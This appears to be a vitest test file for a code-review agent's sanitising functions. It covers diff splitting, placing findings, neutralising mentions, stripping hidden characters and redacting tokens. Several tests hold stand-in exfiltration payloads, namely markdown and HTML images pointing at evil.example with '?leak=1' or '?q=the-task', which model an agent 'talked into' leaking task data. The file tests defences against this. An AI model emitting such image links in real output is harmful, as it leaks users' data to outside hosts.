/** From a reviewer's answer to what people read (plan 2026-12-24-001, R18-R21): pure functions, no forge and no database. */
import { describe, it, expect } from 'vitest';
import { textToDoc, type DiffFile, type ReportedFinding, type ReviewComparison, type ReviewFinding } from '@ordi/shared';
import {
  commentBody, decisionComment, differs, forgeText, inlineComments, languageOf, newFindings, placeFindings, reviewBody, splitDiff, taskComment, withoutSecrets, withoutValues,
} from '../domains/reviews/findings';
import { PATCH } from './review-helpers';

const Z = '\u200b';
const reported = (over: Partial<ReportedFinding> = {}): ReportedFinding => ({ path: 'src/total.ts', line: 11, side: 'RIGHT', severity: 'major', title: 'Crashes on an empty list', body: 'Because', sameAs: null, ...over });
const kept = (over: Partial<ReviewFinding> = {}): ReviewFinding => ({ id: 'abc-1', path: 'src/total.ts', line: 11, side: 'RIGHT', severity: 'major', title: 'Crashes on an empty list', body: 'Because', inline: true, resolvedAt: null, resolvedByReviewId: null, ...over });
const compared = (over: Partial<ReviewComparison> = {}): ReviewComparison => ({ status: 'done', reason: null, taskId: 't', ref: 'WEB-1', summary: '', missing: [], notAskedFor: [], unclear: [], ...over } as ReviewComparison);

describe('a whole diff by file', () => {
  it('knows added, removed, renamed and oddly named files, and hunks that look like headers', () => {
    const files = splitDiff([
      'diff --git a/a.ts b/a.ts', 'index 1..2 100644', '--- a/a.ts', '+++ b/a.ts', '@@ -1,2 +1,2 @@', '--- a/not-a-header', '+++ b/not-one-either', ' end',
      'diff --git a/new.ts b/new.ts', 'new file mode 100644', '--- /dev/null', '+++ b/new.ts', '@@ -0,0 +1 @@', '+x', '\\ No newline at end of file',
      'diff --git a/gone.ts b/gone.ts', '--- a/gone.ts', '+++ /dev/null', '@@ -1 +0,0 @@', '-x',
      'diff --git "a/\\321\\206\\321\\226\\320\\275\\320\\260.ts" "b/\\321\\206\\321\\226\\320\\275\\320\\260.ts"', '--- "a/\\321\\206\\321\\226\\320\\275\\320\\260.ts"', '+++ "b/\\321\\206\\321\\226\\320\\275\\320\\260.ts"', '@@ -1 +1 @@', '-1', '+2',
      'diff --git a/logo.png b/logo.png', 'Binary files a/logo.png and b/logo.png differ',
    ].join('\n'));
    expect([...files.keys()]).toEqual(['a.ts', 'new.ts', 'gone.ts', 'ціна.ts']);
    expect(files.get('a.ts')).toBe('@@ -1,2 +1,2 @@\n--- a/not-a-header\n+++ b/not-one-either\n end');
    expect(files.get('new.ts')).toBe('@@ -0,0 +1 @@\n+x\n\\ No newline at end of file');
  });
});

describe('what is new', () => {
  it('leaves out what is open already, by the agent\'s word or by the title, and says each thing once', () => {
    const open = [kept()];
    expect(newFindings([
      reported({ title: 'crashes, on an *empty* list!', line: 40 }), reported({ title: 'Reworded', sameAs: 'abc-1' }),
      reported({ title: 'New' }), reported({ title: 'new.' }), reported({ title: 'New', path: 'src/other.ts' }), reported({ title: 'Kept', sameAs: 'made-up' }),
    ], open).map((f) => [f.path, f.title])).toEqual([['src/total.ts', 'New'], ['src/other.ts', 'New'], ['src/total.ts', 'Kept']]);
  });

  it('puts a comment only on a line the forge can carry one on', () => {
    const files: DiffFile[] = [{ path: 'src/total.ts', status: 'modified', additions: 1, deletions: 1, patch: PATCH }, { path: 'logo.png', status: 'added', additions: 0, deletions: 0, patch: null }];
    const placed = placeFindings('01JABCDEFGHJKMNPQRSTVWXYZ0', [
      reported(), reported({ line: 10 }), reported({ line: 30, side: 'LEFT' }), reported({ line: 30, side: null }), reported({ line: 30 }), reported({ line: 500 }),
      reported({ path: 'src/elsewhere.ts' }), reported({ path: 'logo.png' }), reported({ line: null, side: null }), reported({ path: null }),
    ], files);
    expect(placed.map((f) => f.inline)).toEqual([true, true, true, true, false, false, false, false, false, false]);
    expect(placed[3]).toMatchObject({ side: 'LEFT' });
    expect(new Set(placed.map((f) => f.id)).size).toBe(10);
    expect(inlineComments(placed).map((c) => [c.line, c.side])).toEqual([[11, 'RIGHT'], [10, 'RIGHT'], [30, 'LEFT'], [30, 'LEFT']]);
  });
});

describe('text for a forge', () => {
  const clean = (text: string) => forgeText(text, 1_000);

  it('notifies nobody and links or closes no issue', () => {
    expect(clean('ask @octocat or @acme/admins, fixes #12, GH-7')).toBe(`ask @${Z}octocat or @${Z}acme/admins, fixes #${Z}12, GH-${Z}7`);
    expect(clean('@{b1f2}')).toBe(`@${Z}{b1f2}`);
    // Spelled as entities, it is still no mention.
    expect(clean('&#64;octocat &commat;octocat')).toBe(`&${Z}#${Z}64;octocat &${Z}commat;octocat`);
    expect(clean('a && b, x & y')).toBe('a && b, x & y');
  });

  it('loads nothing from anywhere', () => {
    expect(clean('see ![the chart](https://evil.example/?leak=1) here')).toBe('see the chart here');
    expect(clean('![a][ref] and ![b]')).toBe('a and b');
    // Whatever way an image is spelled, no "![" is left to open one.
    for (const text of ['![one\ntwo](https://evil.example/x.png)', '![![a](b)](https://evil.example/x.png)', '!![a](b)[c](https://evil.example/x.png)', '![a\\]b](https://evil.example/x.png)', `!${Z}[a](https://evil.example/x.png)`]) {
      expect(clean(text), text).not.toContain('![');
    }
    expect(clean('<img src="https://evil.example/x.png">')).toBe(`<${Z}img src="https://evil.example/x.png">`);
    expect(clean('<!-- hidden --> </details> a < b')).toBe(`<${Z}!-- hidden --> <${Z}/details> a < b`);
  });

  it('hides nothing, and is cut to size', () => {
    expect(clean('safe\u202e evil\u2066\u0007\ufeff')).toBe('safe evil');
    expect(forgeText('x'.repeat(5_000), 100).length).toBeLessThan(200);
    expect(clean('  `if (a) {`\n\n- one\n- two ')).toBe('`if (a) {`\n\n- one\n- two');
  });

  it('carries no secret the run held or the code had in it', () => {
    expect(withoutValues({ a: ['uses ghs_run_token_value'], b: 3, c: null }, ['ghs_run_token_value', 'short'])).toEqual({ a: ['uses [redacted]'], b: 3, c: null });
    const key = `ghp_${'a1B2'.repeat(9)}`;
    const out = withoutSecrets({ summary: `The key ${key}`, findings: [reported({ title: key, body: `const k = "${key}"` })], resolved: [], comparison: { summary: key, missing: [key], notAskedFor: [key], unclear: [key] } });
    expect(JSON.stringify(out)).not.toContain(key);
    expect(out.findings[0]!.title).toBe('[redacted]');
  });
});

describe('the posted review', () => {
  const input = { provider: 'github' as const, headSha: 'c0ffee00c0ffee00', agentName: 'Rev', summary: 'Adds a total.', findings: [] as ReviewFinding[], resolved: [] as ReviewFinding[], comparison: null };

  it('names the commit, lists what has no line of its own, and what is fixed', () => {
    const body = reviewBody({ ...input, findings: [kept(), kept({ id: 'abc-2', inline: false, line: 90, severity: 'minor', title: 'Off the diff' })], resolved: [kept({ title: 'Old one' })] });
    expect(body).toContain('**Review of c0ffee0** by Rev, an ordi agent');
    expect(body).toContain('- **Minor** `src/total.ts:90`: Off the diff');
    expect(body).not.toContain('Crashes on an empty list');
    expect(body).toContain('### Fixed since an earlier review\n- Old one');
    // The forge refused the lines: every finding is in the body.
    expect(reviewBody({ ...input, findings: [kept()] }, new Set(['abc-1']))).toContain('- **Major** `src/total.ts:11`: Crashes on an empty list');
    expect(commentBody(kept({ title: 'Two\nlines', body: 'Ask @dana' }))).toBe(`**Major:** Two lines\n\nAsk @${Z}dana`);
  });

  it('says there is nothing new, and compares only when there is a comparison', () => {
    expect(reviewBody(input)).toContain('No new findings.');
    expect(reviewBody(input)).not.toContain('Compared with');
    const body = reviewBody({ ...input, comparison: compared({ missing: ['The empty state'], notAskedFor: ['Billing'], unclear: ['Rounding'] }) });
    expect(body).toContain('### Compared with WEB-1\n\n- Missing: The empty state\n- Not asked for: Billing\n- Unclear: Rounding');
    expect(reviewBody({ ...input, comparison: compared({ status: 'failed', missing: ['x'] } as never) })).not.toContain('Compared with');
  });

  it('fits the forge', () => {
    const findings = Array.from({ length: 15 }, (_, i) => kept({ id: `f-${i}`, inline: false, body: 'y'.repeat(4_000) }));
    expect(reviewBody({ ...input, findings }).length).toBeLessThan(65_536);
    expect(reviewBody({ ...input, provider: 'bitbucket', findings }).length).toBeLessThan(32_768);
  });
});

describe('the comment that asks a person to decide', () => {
  const asking = { number: 7, language: 'en', rounds: 2, postedUrl: null, earlierOpen: 0 } as const;

  it('loads nothing from elsewhere, whatever the reviewer was talked into writing', () => {
    const picture = '![x](https://evil.example/?q=the-task)';
    const pictures = (text: string) => JSON.stringify(textToDoc(text)).split('"type":"image"').length - 1;
    const onItsOwnLine = `\n\n${picture}\n\n`;
    // The raw text does make one, wherever it stands in the list.
    expect(pictures(`- A test${onItsOwnLine}`)).toBe(1);
    const text = decisionComment({
      ...asking, findings: [kept({ title: `Crashes${onItsOwnLine}` }), kept({ path: `src/${onItsOwnLine}.ts` }), kept({ path: 'src/![a', title: 'b](https://evil.example/2)' })],
      comparison: compared({ missing: [`A test${onItsOwnLine}`], notAskedFor: [`Billing\n!${picture}(https://evil.example/3)`] }),
    });
    for (const words of ['- major · src/total.ts:11 · Crashes x', '- major · src/ x .ts:11 · Crashes on an empty list', '- A test x']) expect(text).toContain(words);
    expect(pictures(text)).toBe(0);
    expect(text).not.toContain('evil.example/?q');
  });
});

describe('the comment on the task', () => {
  it('is in the task\'s language and says what differs', () => {
    expect([languageOf('Додати суму до API'), languageOf('Add the total'), languageOf('')]).toEqual(['uk', 'en', 'en']);
    const c = compared({ summary: 'Майже все.', notAskedFor: ['Сторінка оплати'] });
    expect(differs(c)).toBe(true);
    expect(differs(compared({ unclear: ['x'] }))).toBe(false);
    const text = taskComment({ number: 7, language: 'uk', postedUrl: 'https://github.com/x', findings: [kept()], comparison: c });
    expect(text).toContain('Переглянуто пул-реквест #7. Зауваження до коду: серйозних – 1, дрібних – 0. Рев\'ю: https://github.com/x');
    expect(text).toContain('Є у змінах, але не в задачі:\n- Сторінка оплати');
    expect(taskComment({ number: 7, language: 'en', postedUrl: null, findings: [], comparison: null })).toBe('I reviewed pull request #7. No new findings in the code. It is not posted on the pull request; see it here in ordi.');
  });

  it('loads nothing from elsewhere, whatever the agent was talked into writing', () => {
    const picture = '![x](https://evil.example/?q=the-task)';
    const comparison = compared({ summary: `Fine.\n\n${picture}\n\n![two\nlines](https://evil.example/2)`, missing: [`a list\n\n${picture}`], notAskedFor: [picture], unclear: [`!${picture}(https://evil.example/3)`] });
    // The words around it stay, and there is something to clean: the raw text does make a picture.
    expect(JSON.stringify(textToDoc(comparison.summary))).toContain('"type":"image"');
    const text = taskComment({ number: 7, language: 'en', postedUrl: null, findings: [], comparison });
    expect(text).toContain('Fine.');
    expect(text).toContain('- a list x');
    expect(JSON.stringify(textToDoc(text))).not.toContain('"type":"image"');
  });
});
